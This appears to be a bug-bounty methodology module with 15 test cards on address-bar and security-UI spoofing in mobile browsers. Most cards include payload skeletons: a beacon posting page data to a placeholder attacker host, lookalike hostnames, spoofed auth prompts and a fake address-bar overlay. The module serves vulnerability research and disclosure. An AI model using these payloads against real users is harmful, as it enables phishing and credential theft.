---
description: >-
  15 test cards for address-bar and security-UI spoofing: pending navigation,
  dialogs racing navigation, blob/data display, elision, virtual URLs,
  chromeless surfaces.
---

# SPF · URL Display and UI Spoofing

Mobile screens give users one reliable security signal: the text of the address bar (and the dialogs that name an origin). This module hunts states where **the UI names one origin while another controls the content**.

**Root cause pattern:** the displayed URL is taken from a _pending_, _virtual_ or _overridden_ entry instead of the last committed origin; display-layer elision hides the registrable domain; or attacker pixels sit where trusted UI is expected.

**Attacker models:** `W` page in a tab · `L` link that opens the page. **Gesture budget matters most here:** browser programs usually exclude anything that needs a tap or interaction — design every PoC to run at load time (`G0`). **Typical programs that pay:** browser programs (low tier), sometimes app programs as "phishing via in-app web view".

{% hint style="info" %}
**Start here.** SPF-01/02 (timing-based freezes are the longest-lived class), SPF-04/05 (display elision on narrow screens), SPF-13 (native display-override primitives — rare but high value). Run the spoof battery against the **upstream browser at the same engine milestone** first: if it reproduces there, it is an engine bug and most vendor programs will not pay.
{% endhint %}

| ID     | Case                                                                         | Attacker | Gesture | Oracle            | Typical program fit |
| ------ | ---------------------------------------------------------------------------- | -------- | ------- | ----------------- | ------------------- |
| SPF-01 | Pending-navigation freeze (hanging port, 204, never-committing load)         | W        | G0      | UI-vs-origin pair | browser             |
| SPF-02 | Blocking dialog / sync script racing an async navigation                     | W        | G0      | UI-vs-origin pair | browser             |
| SPF-03 | Blank / initial-document / `about:blank` omnibox with written content        | W        | G0      | UI-vs-origin pair | browser             |
| SPF-04 | `blob:` / `data:` / `filesystem:` display: tail shown, fragment read as host | W        | G0      | UI-vs-origin pair | browser             |
| SPF-05 | Long-subdomain, bidi and mixed-direction elision at narrow widths            | W        | G0      | UI-vs-origin pair | browser             |
| SPF-06 | Search-results / vendor-host path display                                    | W, L     | G0      | UI-vs-origin pair | browser             |
| SPF-07 | Chromeless surfaces: popups, PiP, fullscreen, in-app header showing title    | W        | G0–G1   | UI-vs-origin pair | browser / app       |
| SPF-08 | Virtual URLs (reader, offline, cache, translation proxy, error page)         | W, L     | G0      | UI-vs-origin pair | browser             |
| SPF-09 | Redirect to non-http / invalid scheme leaving a stale URL                    | W        | G0      | UI-vs-origin pair | browser             |
| SPF-10 | Session restore, back/forward, history-state, bfcache                        | W        | G0–G2   | UI-vs-origin pair | browser             |
| SPF-11 | Indicator and dialog attribution (padlock, port, JS dialogs, prompts)        | W, F     | G0      | UI-vs-origin pair | browser             |
| SPF-12 | Overlay of native chrome (fixed elements, safe area, bars)                   | W        | G0      | screenshot        | browser / app       |
| SPF-13 | Native display-override primitives reachable by untrusted content            | W        | G0      | native result     | app                 |
| SPF-14 | Secondary surfaces: tab switcher, previews, share sheet, history             | W        | G0      | screenshot        | browser             |
| SPF-15 | _(added)_ Userinfo / lookalike-separator display (`@`, `\`, `。`, `／`)        | W, L     | G0      | UI-vs-origin pair | browser             |

**Oracle for the whole module — the UI-vs-origin pair:** capture (1) a screenshot of the security UI and (2) a listener beacon of the _real_ `location.href`/`origin` with matching timestamps; both must come from the same run.

```html
<!-- shared beacon, include in every SPF page -->
<script>
const b = () => navigator.sendBeacon('https://<attacker-host>/log?case=<CASE-ID>',
  JSON.stringify({href:location.href, origin:location.origin, t:Date.now(), w:innerWidth}));
addEventListener('load', () => { b(); setInterval(b, 1500); });
</script>
```

<details>

<summary><strong>SPF-01 — Pending-navigation freeze (hanging port, 204, never-committing load)</strong></summary>

**Why it works:** when a navigation does not commit, the omnibox may show the _pending_ URL while the old (attacker) document stays visible.

**Attacker / gesture:** `W` · `G0` · **Class:** CWE-451

**Steps**

1. Serve the page below from `<attacker-host>`; open it in the target, the upstream browser and the reference shell.
2. Navigate to a **blackhole** (a TCP port on `<attacker-host>` that accepts and never answers, or a path returning `204`); repeat on a timer so the pending state persists.
3. Screenshot the omnibox every few seconds; compare with the beacon.

**Payload skeleton**

```html
<h1>Attacker content (lab marker)</h1>
<script>
function spoof(){ location.href = 'https://<attacker-host>:<blackhole-port>/'; }
setTimeout(spoof, 800); setInterval(spoof, 9800);
</script>
```

Variants: path returning `204 No Content`; response with `Content-Length` larger than the body; slow-loris-style trickle (your own server only).

**Oracle:** UI-vs-origin pair — omnibox shows the pending target, beacon `href` is the attacker page.

**Controls:** a normal slow response should leave the _old_ URL until commit.

**Differential baseline:** upstream browser at same milestone; if identical, engine issue.

**Lab note:** spoofing a _third-party_ host's name requires hanging a connection **to that host**; demonstrate with a hostname you control that mimics the trusted one — adjust to the target; do not contact third parties.

**Sweep:** port elision settings, HTTP vs HTTPS, redirects to a hanging host, `meta refresh`.

**Kill rules:** the UI keeps the committed URL or shows a loading indicator that cannot be hidden; needs the user to tap during the freeze.

**Impact:** phishing-grade spoof, low tier; stronger if autofill/permission prompts follow the displayed host (SPF-11, CRD-02).

**Chains to:** CRD-02, TRU-06 · **Prior art:** CVE-2020-9987, CVE-2016-9473, CVE-2025-24128.

</details>

<details>

<summary><strong>SPF-02 — Blocking dialog or synchronous script racing an async navigation</strong></summary>

**Why it works:** the browser updates the omnibox before the navigation commits; a synchronous `prompt()`/busy loop blocks the commit, so trusted UI shows the new origin over old content.

**Attacker / gesture:** `W` · `G0` (the dialog is script-triggered) · **Class:** CWE-451 / CWE-362

**Steps**

1. Open a popup/new tab, write attacker markup with `document.write`, start an async navigation to a trusted URL, then call a blocking dialog or loop.
2. Observe omnibox vs content before and after dismissing the dialog; check whether the state _persists_ after refresh/gestures.

**Payload skeleton**

```html
<script>
const w = window.open('about:blank');
w.document.write('<h1>Attacker content (lab marker)</h1>');
setTimeout(() => { w.location = 'https://<trusted-lookalike-host>/'; w.prompt('lab'); }, 200);
</script>
```

Variants: `alert`, `confirm`, `print()`, synchronous XHR, 5-second spin loop.

**Oracle:** UI-vs-origin pair.

**Controls:** without the dialog the navigation commits normally.

**Differential baseline:** upstream browser/engine milestone.

**Sweep:** top-level vs popup; with/without `noopener`; iOS vs Android.

**Kill rules:** needs the user to dismiss the dialog _and_ the state then corrects itself; popup blocker prevents the popup at G0.

**Impact:** persistent spoof (survives refresh) is the high-value variant.

**Chains to:** CRD-02 · **Prior art:** Chromium tracker 516836297 (persistent spoof via thread blocking), CVE-2026-13842 (Chrome for iOS omnibox spoof).

</details>

<details>

<summary><strong>SPF-03 — Blank / initial-document / about:blank omnibox with written or inherited content</strong></summary>

**Why it works:** `about:blank` documents have no network origin; some UIs show nothing (or the previous URL), while script has written arbitrary content (and may inherit the opener's origin).

**Attacker / gesture:** `W` · `G0` · **Class:** CWE-451

**Steps**

1. `window.open('about:blank')` and `document.write` a login-lookalike; check omnibox text, padlock and title.
2. From a _trusted-looking_ flow (redirect through a trusted host then `about:blank`), check whether the previous host stays displayed.
3. Try `javascript:` URLs inside popups and `srcdoc` frames; `history.replaceState` on blank documents.

**Payload skeleton**

```js
const w = window.open('about:blank'); w.document.write('<h1>Attacker content (lab marker)</h1>');
```

**Oracle:** UI-vs-origin pair (screenshot shows blank or stale host; beacon shows the blank doc's inherited origin).

**Controls:** upstream browser shows `about:blank`.

**Differential baseline:** upstream and reference shell.

**Kill rules:** UI explicitly shows `about:blank`.

**Chains to:** BRG-06 · **Prior art:** CVE-2025-24113, CVE-2026-5898 (Chromium tracker 470295118: blank omnibox on Chrome for iOS reached through a crafted `about:blank` page; fixed).

</details>

<details>

<summary><strong>SPF-04 — blob:, data: and filesystem: display: tail shown, fragment read as host</strong></summary>

**Why it works:** `blob:https://attacker/uuid#https://trusted.example` is rendered by taking the _end_ of the string (or by splitting on the wrong delimiter), so the user sees the fragment as if it were the host.

**Attacker / gesture:** `W` · `G0` · **Class:** CWE-451

**Steps**

1. Create a blob document; navigate a window to `blob:` + fragment that looks like a trusted URL; pad with `?`/`#` filler so the front is truncated.
2. Same for `data:` URLs with long prefixes (`data:text/html;charset=utf-8;base64,…#https://trusted.example`).
3. Compare the omnibox rendering at default and narrow widths, RTL locale, large fonts.

**Payload skeleton**

```js
const u = URL.createObjectURL(new Blob(['<h1>Attacker content (lab marker)</h1>'],{type:'text/html'}));
window.open(u + '#' + 'x'.repeat(120) + '?https://<trusted-lookalike-host>/');
```

**Oracle:** UI-vs-origin pair.

**Controls:** upstream browser shows `blob:` at the start.

**Differential baseline:** upstream and reference.

**Sweep:** tab switcher, history list, share sheet (SPF-14).

**Kill rules:** UI shows a scheme prefix first.

**Chains to:** SPF-14 · **Prior art:** CVE-2025-24113.

</details>

<details>

<summary><strong>SPF-05 — Long-subdomain, bidi and mixed-direction elision at narrow widths</strong></summary>

**Why it works:** the display layer elides long hosts (showing the beginning) or reorders bidirectional text; the registrable domain ends up off-screen or visually reordered.

**Attacker / gesture:** `W`, `L` · `G0` · **Class:** CWE-451 (not a pure IDN-homograph issue)

**Steps**

1. Host on wildcard DNS: `https://<trusted-brand-label>.<padding-labels>.<attacker-host>/`.
2. Test RTL labels (Arabic/Hebrew) mixed with LTR, punycode forms, in portrait, landscape, split view and large-font accessibility sizes.
3. Screenshot the omnibox and the tab switcher.

**Payload skeleton (hostnames)**

```
login.trusted-brand.account.verify.session.<attacker-host>
xn--<rtl-label>.login.<trusted-brand>.xn--<rtl-label>.<attacker-host>
```

**Oracle:** UI-vs-origin pair — screenshot shows the trusted-looking label; beacon shows `<attacker-host>`.

**Controls:** the upstream browser shows the registrable domain.

**Kill rules:** **pure IDN homograph (lookalike characters) is excluded by many browser programs** — frame this as _display truncation/reordering_ and state the difference; needs the user to scroll/long-press → higher gesture.

**Impact:** low-to-medium; strongest when the spoofed label matches a brand the user trusts.

**Chains to:** CRD-02 · **Prior art:** CVE-2024-11695, CVE-2016-5267.

</details>

<details>

<summary><strong>SPF-06 — Search-results and vendor-host path display: attacker text rendered as a trusted host or query chip</strong></summary>

**Why it works:** the omnibox shortens URLs on the vendor's own search/portal host into a "query chip"; an attacker-controlled path or parameter can be crafted so the chip text (or the stripped URL) looks like another site.

**Attacker / gesture:** `W`, `L` · `G0` · **Class:** CWE-451

**Steps**

1. Open vendor-host URLs with attacker text in the query/path (`/search?text=<lookalike-host>`, path traversal forms, `@`, `%2f`, encoded dots).
2. Check how the omnibox renders them: chip vs host vs full URL.
3. Look for result pages that **reflect your text as a link or title** (content injection on the trusted host) — the displayed URL is then _truly_ trusted, which is a different, higher-value class.

**Payload skeleton**

```
https://<vendor-search-host>/search?text=https%3A%2F%2F<trusted-host>%2F
https://<vendor-search-host>/<path>/..%2f..%2f<trusted-host>
```

**Oracle:** UI-vs-origin pair.

**Controls:** normal queries render as chips with the query text only.

**Kill rules:** chip shows a _query_, not a host (that is the design); reflected text is escaped.

**Chains to:** FTR-04 · **Prior art:** CVE-2024-38083 (Edge Mobile spoof via Bing search).

</details>

<details>

<summary><strong>SPF-07 — Chromeless surfaces: popups, picture-in-picture, fullscreen, in-app browser header that shows title instead of host</strong></summary>

**Why it works:** some surfaces have no address bar, or show the page _title_ (attacker-controlled) where the host should be.

**Attacker / gesture:** `W` · `G0–G1` · **Class:** CWE-1021

**Steps**

1. Open popups/windows via `window.open` with features; check for an address bar on each platform.
2. Fullscreen (`requestFullscreen`), PiP (`documentPictureInPicture` on desktop), `display-mode` PWAs: does any trusted UI remain, and for how long?
3. In-app browsers/WebViews: what does the header show — host, title, nothing? Set `<title>` to a lookalike host.

**Payload skeleton**

```html
<title>trusted-brand.example — Sign in</title>
<script>document.documentElement.requestFullscreen?.()</script>
```

**Oracle:** UI-vs-origin pair.

**Controls:** upstream browser always shows the host in popups.

**Kill rules:** fullscreen needs a tap (G1) and shows a "press to exit" banner naming the real host → higher gesture; most programs exclude.

**Impact:** high for in-app browsers where the header is the _only_ indicator.

**Chains to:** TRU-06 · **Prior art:** CVE-2024-38093 (Edge picture-in-picture spoof), CVE-2021-44683.

</details>

<details>

<summary><strong>SPF-08 — Virtual URLs (reader, offline copy, cache, translation proxy, error page) naming an origin that did not supply the content</strong></summary>

**Why it works:** these features show the _original_ URL in the omnibox while rendering a derived document; if attacker input controls the "original URL" or the derived content, the omnibox vouches for content it did not fetch.

**Attacker / gesture:** `W`, `L` · `G0–G1` · **Class:** CWE-451

**Steps**

1. List virtual-URL features: reader/distiller, offline/saved copies, cache or "turbo" proxies, translated pages, error/interstitial pages that take a `url=`/`reload=` parameter.
2. Where a parameter feeds the displayed URL (`…?reload=<url>`), test whether the omnibox adopts it **before validation** and whether corrective navigation is then blocked.
3. Feed content you control through the feature (a page that becomes the "reader" output) and compare displayed vs real origin.

**Payload skeleton**

```
<internal-or-offline-scheme>://<page>?reload=https://<trusted-lookalike-host>/
<proxy-host>/<translate-or-cache-path>?url=https://<attacker-host>/
```

**Oracle:** UI-vs-origin pair.

**Controls:** the same feature with a normal URL displays that URL and its real content.

**Kill rules:** internal pages not reachable from web content; requires an unusual gesture sequence.

**Chains to:** FTR-01, NAV-06 · **Prior art:** Chromium tracker 513507830 (Chrome for iOS: the `reload=` parameter of an offline page was written to the displayed URL before scheme validation, and the corrective navigation was then blocked; marked fixed; the public report is a source-level analysis, so treat it as a lead for other vendors' offline/cache pages).

</details>

<details>

<summary><strong>SPF-09 — Redirect to a non-http, invalid or unknown scheme leaving a stale URL</strong></summary>

**Why it works:** when a navigation fails or is handed to another app, the omnibox may keep the _previous_ URL, or adopt the unknown scheme's text, while the old content stays.

**Attacker / gesture:** `W` · `G0` · **Class:** CWE-451

**Steps**

1. Server-side `302` to `foo://x`, `internal://x`, `about:foo`, `intent:` (Android), a custom scheme of another app, a malformed URL.
2. Repeat with `meta refresh`, `location.assign`, and link clicks; screenshot omnibox and content after each.

**Payload skeleton (raw HTTP)**

```
HTTP/1.1 302 Found
Location: <unknown-scheme>://<trusted-lookalike-host>/
```

**Oracle:** UI-vs-origin pair.

**Controls:** a redirect to https shows the final URL.

**Kill rules:** the omnibox shows the unknown scheme text faithfully.

**Chains to:** NAV-01 · **Prior art:** CVE-2025-27424, CVE-2025-27426.

</details>

<details>

<summary><strong>SPF-10 — Session restore, back/forward, history-state and bfcache showing a previous origin</strong></summary>

**Why it works:** restored or bfcached documents re-create UI state from stored URLs; `history.pushState/replaceState` can set a URL that differs from content; some UIs trust stored "virtual" URLs.

**Attacker / gesture:** `W` · `G0–G2` · **Class:** CWE-451

**Steps**

1. `history.replaceState(null,'','/<lookalike-path>')` (same-origin only — test what the UI shows for long/odd paths).
2. Navigate away and back (bfcache), kill and relaunch the app (session restore), use the tab switcher; compare omnibox vs content each time.
3. Use `pageshow`/`persisted` to swap content after restore.

**Payload skeleton**

```js
history.replaceState(null, '', '/' + 'a/'.repeat(40) + '<lookalike-host>/login');
addEventListener('pageshow', e => { if (e.persisted) document.body.innerHTML = '<h1>Attacker content (lab marker)</h1>'; });
```

**Oracle:** UI-vs-origin pair after restore.

**Controls:** upstream browser after restore.

**Kill rules:** the URL is same-origin and the host stays correct (path-only changes are not a spoof).

**Prior art:** no public reference collected.

</details>

<details>

<summary><strong>SPF-11 — Indicator and dialog attribution: padlock, port elision, JS dialogs, HTTP-auth, download and external-app prompts</strong></summary>

**Why it works:** prompts and indicators are built from a _different_ origin source than the omnibox (opener, last committed, pending), or hide ports/`http` downgrades.

**Attacker / gesture:** `W`, `F` · `G0` · **Class:** CWE-451 / CWE-1021

**Steps**

1. Trigger each prompt: JS dialog, HTTP Basic auth challenge (`401` from your listener), permission prompt, download prompt, external-app prompt, payment/credential prompts.
2. Do it from: top frame, cross-origin iframe, popup, page mid-navigation (SPF-01/02), redirect chain.
3. Read the origin named in each prompt; compare with the beacon origin and the omnibox.

**Payload skeleton (HTTP auth)**

```
HTTP/1.1 401 Unauthorized
WWW-Authenticate: Basic realm="Sign in to <trusted-lookalike-host>"
```

**Oracle:** UI-vs-origin pair for the _prompt_.

**Controls:** a prompt from a normal top-level load names the correct host.

**Kill rules:** prompt shows the real origin (or the frame's own origin).

**Chains to:** TRU-06, BRG-13 · **Prior art:** CVE-2020-9987 (address-bar state-management spoof in a mobile browser, for the class).

</details>

<details>

<summary><strong>SPF-12 — Overlay of native chrome: fixed elements, safe area, keyboard accessory, scroll-collapsed bar</strong></summary>

**Why it works:** web content extends under the notch/safe area or under a collapsed toolbar; `position: fixed` elements can draw over native-looking UI, especially in in-app browsers with custom headers.

**Attacker / gesture:** `W` · `G0` · **Class:** CWE-1021

**Steps**

1. Page with `viewport-fit=cover`, fixed elements at `top:0` / `bottom:0` drawing a fake address bar/toolbar; scroll to collapse the real bar.
2. Test with the keyboard open (input focus) and in landscape/split view.
3. Screenshot; the real UI must be hidden or imitated.

**Payload skeleton**

```html
<meta name="viewport" content="width=device-width, viewport-fit=cover">
<div style="position:fixed;top:0;left:0;right:0;height:56px;background:#fff;z-index:2147483647">trusted-brand.example 🔒</div>
```

**Oracle:** screenshot of fake UI in place of native UI + beacon.

**Controls:** upstream browser keeps native chrome above content.

**Kill rules:** the fake UI is inside the page area and clearly framed by the real bar.

**Prior art:** Bing for iOS spoofing CVE-2026-58595 (CWE-1021, rendered-layer/frame class).

</details>

<details>

<summary><strong>SPF-13 — Native display-override primitives (host override, title-as-URL, "verified" badges) reachable by untrusted content</strong></summary>

**Why it works:** features meant for partner/mini-app pages let a page _declare what to show_ as its host or badge ("display host", "verified source"). If the native side honours the request from an untrusted origin, spoofing needs no race at all.

**Attacker / gesture:** `W` · `G0` · **Class:** CWE-345 / CWE-451

**Steps**

1. From BRG-01 look for methods named like `overrideHost`, `setDisplayUrl`, `setTitle`, `verified`, `setSecurityLevel`, or generic "host command" channels.
2. Call them from an untrusted page (BRG-02 harness) with a lookalike host and screenshot the omnibox.
3. Also test the **delayed** form: call, then navigate within the same origin.

**Payload skeleton**

```js
window['<bridge>']['<ns>'].overrideHost('<trusted-lookalike-host>');   // exact name from BRG-01
```

**Oracle:** UI-vs-origin pair (host text changed) + native result.

**Controls:** from a trusted origin the call works (positive control); from untrusted it is denied (negative).

**Kill rules:** denied from untrusted origins (the common, correct case) → record clean, keep as a **chain target** for BRG-05/11.

**Impact:** deterministic, gesture-free spoof; typically the highest-paying SPF variant.

**Chains to:** BRG-05, BRG-11 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>SPF-14 — Secondary surfaces: tab switcher, previews, share sheet, history entries</strong></summary>

**Why it works:** each surface re-renders the URL with its own truncation rules; a page that looks fine in the omnibox can look different (or worse) in lists and previews users act on.

**Attacker / gesture:** `W` · `G0` · **Class:** CWE-451

**Steps**

1. Load SPF-04/05 pages; open the tab switcher, recent-tabs/handoff lists, history, bookmarks, share sheet, "send to device" lists.
2. Screenshot each; compare with the omnibox.

**Oracle:** screenshot per surface + beacon.

**Kill rules:** surfaces show the full URL or host first.

**Chains to:** SPF-04, SPF-05 · **Prior art:** no public reference collected.

</details>

<details>

<summary><strong>SPF-15 — (added) Userinfo and lookalike-separator display</strong></summary>

**Why it works:** URLs with userinfo (`https://trusted.example@attacker/`), backslashes, or full-width/ideographic separators are parsed differently by the engine and by the display layer; some UIs print the string before the `@` as the host.

**Attacker / gesture:** `W`, `L` · `G0` · **Class:** CWE-451

**Steps**

1. Navigate to the forms below; check the omnibox, the link-preview, the prompt text and the share sheet.
2. Compare with the real host in the beacon.

**Payload skeleton**

```
https://<trusted-host>@<attacker-host>/
https://<trusted-host>%40<attacker-host>/
https://<trusted-host>\@<attacker-host>/
https://<trusted-host>。<attacker-host>/        (ideographic full stop)
https://<trusted-host>／@<attacker-host>/       (full-width solidus)
```

**Oracle:** UI-vs-origin pair.

**Controls:** upstream browser strips or flags userinfo.

**Kill rules:** UI shows `<attacker-host>` prominently; engine rejects the form.

**Prior art:** no public reference collected.

</details>

## Sweeps and chains

* **Sibling sweep:** every case × {top frame, popup, in-app view, private mode} × {portrait, landscape, split view} × {LTR, RTL} — keep a screenshot matrix.
* **Chains:** SPF-01/02 → CRD-02 (autofill keyed to the displayed host) · SPF-13 + BRG-05 (override primitive + allowlist bypass) · SPF-08 + FTR-01 (virtual URL + reader injection) · SPF-11 → TRU-06 (permission prompt attribution).
* **Regression lane:** replay the battery on every release and after every engine rebase — spoofs return.

## Kill rules for this module

* [ ] Reproduces identically on the upstream browser at the same engine milestone → engine root cause.
* [ ] The spoofed URL was typed, pasted or dragged into the omnibox by the user → upstream treats a non-committed URL the user entered as intended behaviour (Chromium tracker 444986220 closed as intended behaviour, citing the project's security FAQ).
* [ ] Needs a tap/interaction beyond opening the page → most browser programs exclude it (downgrade; reframe only if an app program accepts phishing-in-WebView).
* [ ] Only the _text_ is spoofed and nothing attacker-controlled is displayed beneath it → kill.
* [ ] Pure IDN homograph (lookalike characters) → excluded by many programs; separate it from truncation/reordering bugs.
* [ ] Needs a changed default setting, jailbreak/root, or instrumentation → kill.
* [ ] Public prior art on the same browser and same technique → report only a real variant and say so.

## References

CVE-2020-9987 · CVE-2016-9473 · CVE-2025-24128 · CVE-2025-24113 · CVE-2024-38083 · CVE-2024-38093 · CVE-2021-44683 · CVE-2024-11695 · CVE-2016-5267 · CVE-2025-27424 · CVE-2025-27426 · CVE-2026-13842 · CVE-2026-5898 · CVE-2026-58595 · Chromium tracker issues 470295118, 513507830, 516836297 and 444986220 · Ismael & Abdullah, "Address Bar Spoofing in Contemporary Web Browsers: A Taxonomy, Exploitation Study, and Mitigation Guidelines" (UHD Journal of Science and Technology, 2025; 74 disclosed issues and a public dataset) · Baloch / Rapid7, "Multiple Address Bar Spoofing Vulnerabilities In Mobile Browsers" (2020).
